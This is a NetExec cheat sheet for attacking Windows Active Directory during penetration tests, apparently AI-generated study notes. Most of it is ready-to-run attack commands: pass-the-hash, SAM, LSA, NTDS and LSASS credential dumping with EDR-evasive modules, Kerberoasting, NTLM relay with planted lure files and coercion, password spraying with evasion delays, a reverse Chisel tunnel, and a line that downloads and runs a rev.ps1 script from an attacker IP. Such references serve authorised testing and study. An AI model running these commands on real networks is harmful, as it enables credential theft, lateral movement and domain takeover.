Here is the **comprehensive, well-organized NetExec (NXC) Master Cheat Sheet** with ALL details preserved but grouped logically for rapid access during penetration tests.

---

```yaml
---
tags:
  - cpts
  - oscp
  - penetration-testing
  - "Active Directory"
  - "NetExec"
  - "nxc"
date: "2026-09-12"
status: complete
difficulty: master
---
```

# 🗡️ Master NetExec (NXC) Cheat Sheet

> **🎯 Objective:** Comprehensive reference for enumerating, exploiting, and post-exploiting Windows/Active Directory environments using NetExec (`nxc`).
> 
> *Note: `cme` and `nxc` are interchangeable. `nxc` is the actively maintained fork.*

---

## 📋 Table of Contents
- - [[#1. 🔌 Core Syntax & Authentication]]
- [[#2. 🔍 SMB Enumeration]]
- [[#3. 🏢 LDAP Enumeration]]
- [[#4. 📂 File Operations & Spidering]]
- [[#5. ⚔️ Remote Command Execution]]
- [[#6. 💾 Credential Dumping & Secret Extraction]]
- [[#7. 🔥 Kerberos Attacks]]
- [[#8. 🔗 NTLM Relay & Authentication Coercion]]
- [[#9. 🎯 Password Spraying]]
- [[#10. 🛡️ Vulnerability Scanning]]
- [[#11. 🧩 Utility Modules]]
- [[#12. 🌐 Pivoting & Proxychains]]
- [[#13. 🗄️ NXCDB Database Commands]]
- [[#14. 📊 Output Interpretation & Troubleshooting]]
- [[#The 10 Golden Rules of NetExec]]

---

## 1. 🔌 Core Syntax & Authentication

### Basic Structure
```bash
nxc <protocol> <target> -u <user> -p '<password>'
nxc <protocol> <target> -u <user> -H <NTLM_hash>
```

### Target Formats
- **Single IP:** `10.10.10.1`
- **CIDR Range:** `10.10.10.0/24`
- **Hostname/FQDN:** `dc01.inlanefreight.local` *(Required for Kerberos/LDAP)*
- **File List:** `targets.txt`

### Supported Protocols
`smb` • `ldap` • `winrm` • `mssql` • `rdp` • `ssh` • `ftp` • `wmi`

### Authentication Methods
```bash
# Anonymous / Null Session
nxc smb <target> -u '' -p ''

# Domain Authentication
nxc smb <target> -u <user> -p '<pass>' -d <DOMAIN>

# Local Account Authentication
nxc smb <target> -u <user> -p '<pass>' --local-auth

# Pass-the-Hash (PtH)
nxc smb <target> -u <user> -H <NTLM_HASH>

# Kerberos Authentication (Requires FQDN)
nxc smb <target_fqdn> -u <user> -p '<pass>' -k

# Kerberos with KDC Host (For pivoting/DNS issues)
nxc smb <target_fqdn> -u <user> -p '<pass>' -k --kdcHost <DC_IP>

# Kerberos CCache (Existing ticket)
nxc smb <target_fqdn> --use-kcache

# Kerberos AES Keys
nxc smb <target_fqdn> -u <user> --aesKey <AES_128/AES_256>

# SSH with Private Key
nxc ssh <target> -u <user> --key-file ~/.ssh/id_rsa
```

### Essential Global Flags
| Flag | Description |
|------|-------------|
| `--continue-on-success` | Keeps spraying after finding valid credentials |
| `--no-bruteforce` | Maps User1→Pass1, User2→Pass2 (prevents lockouts) |
| `--local-auth` | Forces local SAM authentication, not domain |
| `--port <PORT>` | Custom port for the protocol |
| `--exec-method <METHOD>` | Execution method: `wmiexec` (default), `smbexec`, `atexec` |
| `--amsi-bypass <FILE>` | Custom AMSI bypass script for PowerShell |
| `--jitter <SECONDS>` | Random delay between requests (evasion) |
| `--threads <NUM>` | Thread count (default: 100, reduce for stealth) |
| `--timeout <SECONDS>` | Connection timeout |

---

## 2. 🔍 SMB Enumeration

### Basic Reconnaissance
```bash
# Password Policy & Lockout Thresholds
nxc smb <target> -u <user> -p '<pass>' --pass-pol

# Enumerate Shares & Permissions
nxc smb <target> -u <user> -p '<pass>' --shares

# Enumerate Disks (C:, D:, etc.)
nxc smb <target> -u <user> -p '<pass>' --disks

# Enumerate Network Interfaces
nxc smb <target> -u <user> -p '<pass>' --interfaces
```

### User & Group Enumeration
```bash
# Enumerate Domain Users
nxc smb <target> -u <user> -p '<pass>' --users

# Export Users to File
nxc smb <target> -u <user> -p '<pass>' --users-export users.txt

# Enumerate Domain Groups
nxc smb <target> -u <user> -p '<pass>' --groups

# List Members of Specific Group
nxc smb <target> -u <user> -p '<pass>' --groups "Domain Admins"

# Enumerate Local Groups
nxc smb <target> -u <user> -p '<pass>' --local-groups

# Brute-Force RIDs (Fallback if LDAP blocked)
nxc smb <target> -u <user> -p '<pass>' --rid-brute 5000

# Enumerate Domain Computers
nxc smb <target> -u <user> -p '<pass>' --computers
```

### Session Enumeration *(Requires Admin)*
```bash
# Active Network Sessions
nxc smb <target> -u <user> -p '<pass>' --sessions

# Interactively Logged-On Users
nxc smb <target> -u <user> -p '<pass>' --loggedon-users

# Filter Logged-On Users
nxc smb <target> -u <user> -p '<pass>' --loggedon-users --loggedon-users-filter "admin"

# Enumerate Running Processes
nxc smb <target> -u <user> -p '<pass>' --processes
```

---

## 3. 🏢 LDAP Enumeration

> ⚠️ **CRITICAL:** LDAP commands require FQDN. Add to `/etc/hosts`:
> ```bash
> echo "<DC_IP> domain.local dc01.domain.local" | sudo tee -a /etc/hosts
> ```

### User Enumeration
```bash
# Enumerate Enabled Domain Users
nxc ldap <target_fqdn> -u <user> -p '<pass>' --users

# Enumerate ONLY Active/Enabled Users
nxc ldap <target_fqdn> -u <user> -p '<pass>' --active-users

# Export Users to File
nxc ldap <target_fqdn> -u <user> -p '<pass>' --users-export users.txt

# Get Domain SID
nxc ldap <target_fqdn> -u <user> -p '<pass>' --get-sid
```

### High-Value Target Hunting
```bash
# Find Users with PASSWD_NOTREQD Flag
nxc ldap <target_fqdn> -u <user> -p '<pass>' --password-not-required

# Find Unconstrained Delegation Targets
nxc ldap <target_fqdn> -u <user> -p '<pass>' --trusted-for-delegation

# Find Protected Groups (adminCount=1)
nxc ldap <target_fqdn> -u <user> -p '<pass>' --admin-count

# Extract gMSA Passwords
nxc ldap <target_fqdn> -u <user> -p '<pass>' --gmsa

# Enumerate Domain Groups
nxc ldap <target_fqdn> -u <user> -p '<pass>' --groups

# List Members of Specific Group
nxc ldap <target_fqdn> -u <user> -p '<pass>' --groups "Domain Admins"
```

---

## 4. 📂 File Operations & Spidering

### Manual File Transfer
```bash
# Download File from Remote Share
nxc smb <target> -u <user> -p '<pass>' --share <share_name> --get-file <remote_file> <local_file>

# Upload File to Remote Share *(Requires WRITE permission)*
nxc smb <target> -u <user> -p '<pass>' --share <share_name> --put-file <local_file> <remote_file>
```

### Automated Spidering
```bash
# Search by Filename Pattern
nxc smb <target> -u <user> -p '<pass>' --spider <share_name> --pattern "txt"

# Search with Regular Expressions
nxc smb <target> -u <user> -p '<pass>' --spider <share_name> --regex "pass|cred|config"

# Search INSIDE File Contents
nxc smb <target> -u <user> -p '<pass>' --spider <share_name> --content --regex "password|secret"

# Spider Multiple Shares
nxc smb <target> -u <user> -p '<pass>' --spider SHARE1,SHARE2,SHARE3 --regex "backup"
```

### Spider Plus Module *(Advanced Mapping)*
```bash
# Map All Shares/Files to JSON *(Excludes noisy system shares)*
nxc smb <target> -u <user> -p '<pass>' -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL

# Download ALL Accessible Files *(Warning: Can be massive/slow)*
nxc smb <target> -u <user> -p '<pass>' -M spider_plus -o READ_ONLY=false

# Custom Output Directory
nxc smb <target> -u <user> -p '<pass>' -M spider_plus -o OUTPUT=/tmp/spider_output READ_ONLY=false

# View JSON Output
cat ~/.nxc/modules/spider_plus/<target>.json | jq
```

### High-Value File Hunting
```bash
# KeePass Databases
nxc smb <target> -u <user> -p '<pass>' --spider Shares --regex ".*\.kdbx$"

# SSH Private Keys
nxc smb <target> -u <user> -p '<pass>' --spider Shares --regex "id_rsa|id_ed25519|\.pem$"

# Backup Files
nxc smb <target> -u <user> -p '<pass>' --spider Shares --regex "\.bak$|\.backup$|\.sql$|\.zip$"

# Configuration Files with Credentials
nxc smb <target> -u <user> -p '<pass>' --spider Shares --regex "web\.config|app\.config|\.env$"

# Office Documents
nxc smb <target> -u <user> -p '<pass>' --spider Shares --regex "\.docx$|\.xlsx$|\.pptx$"
```

---

## 5. ⚔️ Remote Command Execution

### SMB Execution
```bash
# Execute CMD
nxc smb <target> -u <user> -p '<pass>' -x "whoami /all"

# Execute PowerShell
nxc smb <target> -u <user> -p '<pass>' -X "Get-Process"

# Alternative Execution Methods *(If WMI blocked)*
nxc smb <target> -u <user> -p '<pass>' -x "whoami" --exec-method smbexec
nxc smb <target> -u <user> -p '<pass>' -x "whoami" --exec-method atexec
```

### WinRM Execution *(Cleaner, no service creation)*
```bash
# Execute CMD
nxc winrm <target> -u <user> -p '<pass>' -x "whoami"

# Execute PowerShell
nxc winrm <target> -u <user> -p '<pass>' -X "Get-Process"

# Download and Execute Script
nxc winrm <target> -u <user> -p '<pass>' -X "IEX (New-Object Net.WebClient).DownloadString('http://<IP>/rev.ps1')"
```

### WMI Execution
```bash
nxc wmi <target> -u <user> -p '<pass>' -x "whoami"
```

### MSSQL Execution
```bash
# Execute SQL Query
nxc mssql <target> -u <user> -p '<pass>' -q "SELECT @@VERSION"

# Execute Windows Command *(Where supported)*
nxc mssql <target> -u <user> -p '<pass>' -x "whoami"
```

### SSH Execution
```bash
# Password Authentication
nxc ssh <target> -u <user> -p '<pass>' -x "id"

# Private Key Authentication
nxc ssh <target> -u <user> --key-file ~/.ssh/id_rsa -x "id"
```

---

## 6. 💾 Credential Dumping & Secret Extraction

> ⚠️ **Requires Local Admin / SYSTEM privileges**

### Local Secrets
```bash
# Dump SAM Database
nxc smb <target> -u <user> -p '<pass>' --sam

# Dump LSA Secrets *(Cached credentials)*
nxc smb <target> -u <user> -p '<pass>' --lsa
```

### Domain Controller *(NTDS.dit)*
```bash
# Dump via DRSUAPI
nxc smb <dc_target> -u <user> -p '<pass>' --ntds

# Dump via VSS Shadow Copy *(More reliable)*
nxc smb <dc_target> -u <user> -p '<pass>' --ntds vss
```

### LSASS Memory Dumping Modules
```bash
# Standard Dump *(Noisy)*
nxc smb <target> -u <user> -p '<pass>' -M lsassy

# Highly Evasive *(Bypasses many EDRs)*
nxc smb <target> -u <user> -p '<pass>' -M nanodump

# Uses Sysinternals Procdump
nxc smb <target> -u <user> -p '<pass>' -M procdump

# HandleKatz Technique
nxc smb <target> -u <user> -p '<pass>' -M handlekatz
```

### Application & System Credential Modules
```bash
# DPAPI Credential Material
nxc smb <target> -u <user> -p '<pass>' -M dpapi

# LAPS Passwords *(Read from AD)*
nxc smb <target> -u <user> -p '<pass>' -M laps

# gMSA Passwords
nxc smb <target> -u <user> -p '<pass>' -M gmsa

# Stored Wi-Fi Credentials
nxc smb <target> -u <user> -p '<pass>' -M wifi

# KeePass Artifacts
nxc smb <target> -u <user> -p '<pass>' -M keepass

# Veeam Backup Credentials
nxc smb <target> -u <user> -p '<pass>' -M veeam

# mRemoteNG Configurations
nxc smb <target> -u <user> -p '<pass>' -M mremoteng

# PuTTY Keys/Configs
nxc smb <target> -u <user> -p '<pass>' -M putty

# WinSCP Credentials
nxc smb <target> -u <user> -p '<pass>' -M winscp
```

---

## 7. 🔥 Kerberos Attacks

### ASREPRoasting
```bash
# Unauthenticated *(Just need user list)*
nxc ldap <target_fqdn> -u users.txt -p '' --asreproast asrep.txt --kdcHost <DC_IP>

# Authenticated *(Finds ALL vulnerable accounts)*
nxc ldap <target_fqdn> -u <user> -p '<pass>' --asreproast asrep.txt --kdcHost <DC_IP>

# Crack Hashes Offline
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 18200 asrep.txt --show
```

### Kerberoasting
```bash
# Request Tickets for SPN Accounts
nxc ldap <target_fqdn> -u <user> -p '<pass>' --kerberoasting kerb.txt --kdcHost <DC_IP>

# Crack Hashes Offline
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 13100 kerb.txt --show
```

---

## 8. 🔗 NTLM Relay & Authentication Coercion

### Step 1: Find Relay Targets *(SMB Signing Disabled)*
```bash
nxc smb <subnet> --gen-relay-list relay_targets.txt
```

### Step 2: Plant Traps in Writable Shares
```bash
# Slinky (.lnk) Trap
nxc smb <target> -u <user> -p '<pass>' -M slinky -o SERVER=<YOUR_IP> NAME=Payroll

# Drop-SC (.searchConnector-ms) Trap
nxc smb <target> -u <user> -p '<pass>' -M drop-sc -o URL=\\\\<YOUR_IP>\\share SHARE=Public FILENAME=invoice
```

### Step 3: Listen & Relay
```bash
# Listen with Responder *(Disable SMB/HTTP to avoid port conflicts)*
sudo responder -I tun0 -dwv

# Relay Captured Hashes
sudo ntlmrelayx.py -tf relay_targets.txt -smb2support --no-http
```

### Step 4: Coercion Modules *(PetitPotam, DFSCoerce, etc.)*
```bash
# Check All Coercion Vulnerabilities
nxc smb <target> -u '' -p '' -M coerce_plus

# Set Listener IP
nxc smb <target> -u '' -p '' -M coerce_plus -o L=<ATTACKER_IP> ALWAYS=true

# Specific Methods
nxc smb <target> -u '' -p '' -M coerce_plus -o L=<ATTACKER_IP> M=pe   # PetitPotam
nxc smb <target> -u '' -p '' -M coerce_plus -o L=<ATTACKER_IP> M=pr   # PrinterBug
nxc smb <target> -u '' -p '' -M coerce_plus -o L=<ATTACKER_IP> M=dfs  # DFSCoerce
nxc smb <target> -u '' -p '' -M coerce_plus -o L=<ATTACKER_IP> M=sh   # ShadowCoerce
```

### Step 5: Cleanup *(OPSEC Critical)*
```bash
nxc smb <target> -u <user> -p '<pass>' -M slinky -o NAME=Payroll CLEANUP=YES
nxc smb <target> -u <user> -p '<pass>' -M drop-sc -o CLEANUP=True FILENAME=invoice
```

---

## 9. 🎯 Password Spraying

### Basic Spraying
```bash
# Test One Password Against Many Users
nxc smb <target> -u users.txt -p '<PASSWORD>'

# Test Multiple Credentials *(Cartesian product)*
nxc smb <target> -u users.txt -p passwords.txt

# Prevent Brute-Force Pairing *(User1→Pass1, User2→Pass2)*
nxc smb <target> -u users.txt -p passwords.txt --no-bruteforce

# Continue After Success
nxc smb <target> -u users.txt -p '<PASSWORD>' --continue-on-success

# Introduce Randomized Delay *(Evasion)*
nxc smb <target> -u users.txt -p '<PASSWORD>' --jitter 3
```

---

## 10. 🛡️ Vulnerability Scanning

### Critical Vulnerabilities
```bash
# EternalBlue *(MS17-010)*
nxc smb <target> -u '' -p '' -M ms17-010

# Zerologon *(CVE-2020-1472)*
nxc smb <target> -u '' -p '' -M zerologon

# PrintNightmare
nxc smb <target> -u '' -p '' -M printnightmare

# SMBGhost
nxc smb <target> -u '' -p '' -M smbghost

# noPAC *(CVE-2021-42278/42287)*
nxc smb <target> -u <user> -p '<pass>' -M nopac

# NTLM Reflection *(CVE-2025-33073)*
nxc smb <target> -u <user> -p '<pass>' -M ntlm_reflection

# Run All at Once
nxc smb <target> -M ms17-010 -M zerologon -M printnightmare -M smbghost
```

---

## 11. 🧩 Utility Modules

### Information Gathering
```bash
# LAPS Passwords
nxc ldap <target_fqdn> -u <user> -p '<pass>' -M laps

# Machine Account Quota *(Default: 10)*
nxc ldap <target_fqdn> -u <user> -p '<pass>' -M maq

# BloodHound Collection
nxc ldap <target_fqdn> -u <user> -p '<pass>' -M bloodhound -ns <DC_IP> -c All

# Enumerate Antivirus/EDR
nxc smb <target> -u <user> -p '<pass>' -M enum_av

# Azure AD Connect Credentials
nxc smb <target> -u <user> -p '<pass>' -M msol
```

### Credential Discovery
```bash
# Group Policy Preferences *(GPP) Passwords*
nxc smb <target> -u <user> -p '<pass>' -M gpp_password
nxc smb <target> -u <user> -p '<pass>' -M gpp_autologin

# KeePass Discovery & Exploitation
nxc smb <target> -u <user> -p '<pass>' -M keepass_discover
nxc smb <target> -u <user> -p '<pass>' -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=<PATH>
```

### Remote Management
```bash
# Enable RDP
nxc smb <target> -u <user> -p '<pass>' -M rdp -o ACTION=enable

# Disable RDP
nxc smb <target> -u <user> -p '<pass>' -M rdp -o ACTION=disable

# Show Module Options
nxc <protocol> -M <module_name> --options

# List All Available Modules
nxc <protocol> -L
```

---

## 12. 🌐 Pivoting & Proxychains

### Setup
```bash
# 1. Fix /etc/hosts for Kerberos
echo "<DC_INTERNAL_IP> domain.local dc01.domain.local" | sudo tee -a /etc/hosts

# 2. Generate Hosts File Automatically
nxc smb <target> -u <user> -p '<pass>' --generate-hosts-file hosts.txt

# 3. Generate Kerberos Configuration
nxc smb <target> -u <user> -p '<pass>' --generate-krb5-file krb5.conf
```

### Execute Through Proxy
```bash
# SMB Enumeration
proxychains -q nxc smb <INTERNAL_IP> -u <user> -p '<pass>' --shares

# LDAP Enumeration *(Always use --kdcHost)*
proxychains -q nxc ldap dc01.domain.local -u <user> -p '<pass>' --users --kdcHost <DC_INTERNAL_IP>

# ASREPRoast Through Proxy
proxychains -q nxc ldap dc01.domain.local -u users.txt -p '' --asreproast asrep.txt --kdcHost <DC_INTERNAL_IP>

# Spidering Through Proxy
proxychains -q nxc smb <INTERNAL_IP> -u <user> -p '<pass>' --spider Finance --regex "password"
```

### Chisel Tunnel Setup
```bash
# Attack Host: Start Chisel Server
chisel server --reverse --socks5

# Target Host: Connect Back *(via NXC)*
nxc smb <target> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe client <ATTACK_IP>:8080 R:socks"

# Attack Host: Use Proxychains
proxychains -q nxc smb <INTERNAL_IP> -u <user> -p '<pass>' --shares
```

---

## 13. 🗄️ NXCDB Database Commands

### Launch & Workspace Management
```bash
nxcdb                               # Launch database
> workspace list                    # List all workspaces
> workspace create <name>           # Create new workspace
> workspace <name>                  # Switch to workspace
> workspace default                 # Switch back to default
```

### Protocol Context
```bash
> proto smb                         # Enter SMB database context
> proto ldap                        # Enter LDAP database context
> back                              # Return to root context
```

### Credential Management
```bash
> creds                             # View ALL credentials
> creds plaintext                   # View only plaintext passwords
> creds hash                        # View only NTLM hashes
> creds <username>                  # Search for specific user
> creds add                         # Manually add credential
> creds remove <CredID>             # Remove credential
```

### Host & Share Information
```bash
> hosts                             # View all scanned machines
> shares                            # View enumerated shares
> local_admins                      # View local admin mappings
```

### Exporting Data
```bash
> export creds detailed creds.csv       # Export credentials
> export shares detailed shares.csv     # Export shares
> export local_admins admins.csv        # Export local admins
> export hosts detailed hosts.csv       # Export hosts
```

---

## 14. 📊 Output Interpretation & Troubleshooting

### Color Codes
| Color / Symbol | Meaning |
|----------------|---------|
| 🟢 **Green `[+]`** | Valid username and password/hash |
| 🔴 **Red `[-]`** | Invalid credentials (`STATUS_LOGON_FAILURE`) |
| 🟣 **Magenta `[-]`** | Valid credentials but blocked (e.g., `STATUS_ACCOUNT_DISABLED`, `STATUS_PASSWORD_MUST_CHANGE`) |
| 🟡 **`(Pwn3d!)`** | Local Administrator or high privileges |

### Common Status Codes
| Status Code | Meaning |
|-------------|---------|
| `STATUS_LOGON_FAILURE` | Wrong username or password |
| `STATUS_ACCOUNT_DISABLED` | Account is disabled in AD |
| `STATUS_ACCOUNT_LOCKED_OUT` | Account locked (too many failed attempts) |
| `STATUS_PASSWORD_MUST_CHANGE` | Password expired, must be changed |
| `STATUS_ACCESS_DENIED` | Valid credentials but no access to resource |

### Troubleshooting Quick-Fixes
| Issue | Fix |
|-------|-----|
| **Kerberos "Cannot find KDC"** | Add DC to `/etc/hosts` AND use `--kdcHost <DC_IP>` |
| **xfreerdp fails with FQDN** | Use IP instead: `/v:172.16.15.15` AND add `/sec:ntlm` |
| **NXC returns no output** | Check syntax, ensure target is reachable, try `-d <DOMAIN>` |
| **Password spray locking accounts** | Check `--pass-pol` first, use `--jitter 3` |
| **Need to list modules** | `nxc <protocol> -L` |

---

## 🧠 The 10 Golden Rules of NetExec

1. **`nxc` > `cme`:** Always use `nxc`. It's faster, more stable, and actively maintained.

2. **LDAP Needs FQDN:** Kerberos attacks will fail with an IP address. Use `/etc/hosts` and `--kdcHost`.

3. **Relaying Needs No Signing:** `ntlmrelayx` only works against targets with `Signing: False`. Always run `--gen-relay-list` first.

4. **OPSEC Matters:** Modules like `slinky`, `drop-sc`, and `spider_plus` write to disk. **Always clean up** with `CLEANUP=YES`.

5. **Read the Colors:** Green = success, Red = fail, Magenta = blocked, Yellow `(Pwn3d!)` = admin.

6. **Start with `--pass-pol`:** Always check password policy before spraying to avoid lockouts.

7. **Use `--kdcHost` When Pivoting:** Forces Kerberos traffic through your tunnel.

8. **Spidering is Gold:** The best credentials are often found in config files, KeePass databases, and backup files.

9. **Export Everything:** Use `--users-export`, `nxcdb export`, and redirect output to files for later analysis.

10. **Check `nxcdb`:** Every scan automatically stores credentials, hosts, and shares. Query it with `nxcdb` to find what you've already discovered.

---

## 📚 Additional Resources

- **Official Wiki:** https://www.netexec.wiki/
- **GitHub:** https://github.com/Pennyw0rth/NetExec
- **HTB Academy:** https://academy.hackthebox.com/course/preview/using-crackmapexec
- **Active Directory Cheat Sheet:** https://github.com/S1ckB0y1337/Active-Directory-Exploitation-Cheat-Sheet

---

**💾 Save this as `nxc_master_cheatsheet.md` in your Obsidian vault. When you get a foothold, follow the workflow: Recon → Enum → Spray → Exploit → Pivot → Document.**